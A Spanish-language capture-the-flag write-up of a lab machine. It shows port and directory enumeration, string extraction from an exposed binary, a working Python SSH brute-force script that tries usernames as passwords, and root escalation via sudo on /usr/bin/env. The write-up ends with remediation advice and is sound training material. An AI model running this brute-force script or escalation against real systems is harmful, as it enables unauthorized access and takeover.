# Writeup: Legacybughunter

**Categoría:** web · **Nivel:** Facil · **Fecha:** 15-12-2026

## 1. Resumen

La aplicación deja expuesto un archivo el cual nos da la primera flag, con esto ya entendemos cómo funciona el acceso, para posteriormente aplicando un poco de `ingeniería social`, hacer un ataque por fuerza bruta para conectar por SSH, cuneta

## 2. Herramientas y entorno

- Servicio de laboratorio local.
- Maquina virtual kali
- Python 3.13.12 + paramiko (SSH)
- Gobuster v3.8.2
- libcob4

## 3. Enfoque

1. **Reconocimiento:** ver la página principal para identificar de qué trata la web y buscar archivos escondidos.
2. **Hipótesis:** el archivo `legacy` maneja la validación de usuario y contraseña.
3. **Prueba mínima:** acceder mediante fuerza bruta.

## 4. Pasos

Verificar conectividad y escanear puertos:

```bash
ping -c 4 172.17.0.2
nmap -sC -sV -p- 172.17.0.2
```

Enumerar directorios web:

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirb/common.txt
```

Descargar archivo descubierto: legacy

![Descargando archivo expuesto](images/A1_Download.png)

Analizar el binario:

```bash
file legacy
```

Salida:

```text
legacy: ELF 64-bit LSB pie executable, x86-64, version 1 ...
```

Extraer cadenas legibles:

```bash
strings legacy > cadenas.txt
```

**Instalar dependencia y ejecutar legacy**  
 El archivo legacy pedirá la `palabra clave` que viene en el binario:  
`User` : \*\*\*\*  
`Password` : \*\*\*\*

```bash
sudo apt install libcob4 -y
chmod +x legacy
./legacy
```

### 4.1 Código en python para acceder por fuerza bruta

Aplicando la metodología OSINT para alimentar el ataque (access.json).

```python
import json
import paramiko #SSH
from concurrent.futures import ThreadPoolExecutor

host = '172.17.0.2'
puerto = 22

with open('access.json', 'r', encoding='utf-8') as f: datos = json.load(f)

usuarios = list(dict.fromkeys([u.strip().lower() for u in datos.get('users', [])]))

def probar_ssh(user):
    password = user
    cliente = paramiko.SSHClient()
    cliente.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        cliente.connect(host, port=puerto, username=user, password=password, timeout=3)
        print("")
        print(f'Entrando con --> login: {user}   password: {password}')
        stdin, stdout, stderr = cliente.exec_command('id')
        print(stdout.read().decode())
        cliente.close()
        print("")
        return (user, password)
    except paramiko.AuthenticationException:
        print(f'Fallo: {user}:{password}')
    except Exception as e:
        print(f'Error con {user}: {e}')
    finally:
        cliente.close()
    return None

# Prueba por hilo = 4 consultas en paralelo
with ThreadPoolExecutor(max_workers=4) as executor:
    resultados = executor.map(probar_ssh, usuarios)

print("")

for res in resultados:
    if res:
        print(f'Encontrado: {res[0]} / {res[1]}')

```

Una vez terminadas las pruebas nos encontramos con tres usuarios.

```bash
uid=1000(example) gid=1000(example) groups=1000(example)

uid=1001(example2) gid=1001(example2) groups=1001(example2)

uid=1002(example3) gid=1002(example3) groups=1002(example3)
```

Con esto conocemos tres tipos de usuarios, El 1000, 1001 y el 1002,ahora podemos limitar la búsqueda y ejecutar el comando `sudo -l` para probar si alguno puede acceder como root.

```diff
- stdin, stdout, stderr = cliente.exec_command('id') -

+ stdin, stdout, stderr = cliente.exec_command('sudo -l') +

```

Un usuario nos dio un resultado positivo **(ALL) NOPASSWD: /usr/bin/env** donde especifica que se puede acceder como root sin necesidad de introducir contraseña.

```text
Entrando con --> login: ******   password: ******


Matching Defaults entries for ****** on 6bc3111a4c9f:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User ****** may run the following commands on 6bc3111a4c9f:
    (ALL) NOPASSWD: /usr/bin/env

```

Su respectivo comando para elevar privilegios sería:

```bash
sudo /usr/bin/env /bin/sh
```

Ingresando eso al conectarnos nos mostrará “#” y solo para confirmar usamos **`id`** y **`whoami`**

```bash
# id
uid=0(root) gid=0(root) groups=0(root)
# whoami
root
```

## Callejones sin salida

Acceder por fuerza bruta sin antes ver la página para aplicar la metodología OSINT, perdí un tiempo intentando acceder tanto por diccionarios como por claves aleatorias.

## Por qué funciona

- Exposición de un archivo sensible (`legacy`).
- El binario legacy contiene credenciales embebidas.
- El servicio SSH no implementa ningún mecanismo de limite de solicitudes.

## Cómo se corrige

- Eliminar el archivo expuesto.
- Evitar credenciales embebidas.
- Limitar los intentons de autenticacion SSH.
- Gestion de contraseñas donde **user != password** obligatorio.

## Lección en una frase

Un archivo expuesto sin protección puede convertirse en la llave completa del sistema si las credenciales viven dentro de él y el servicio de acceso no limita los intentos, además de no tener ningún tipo de seguridad para acceder como root.
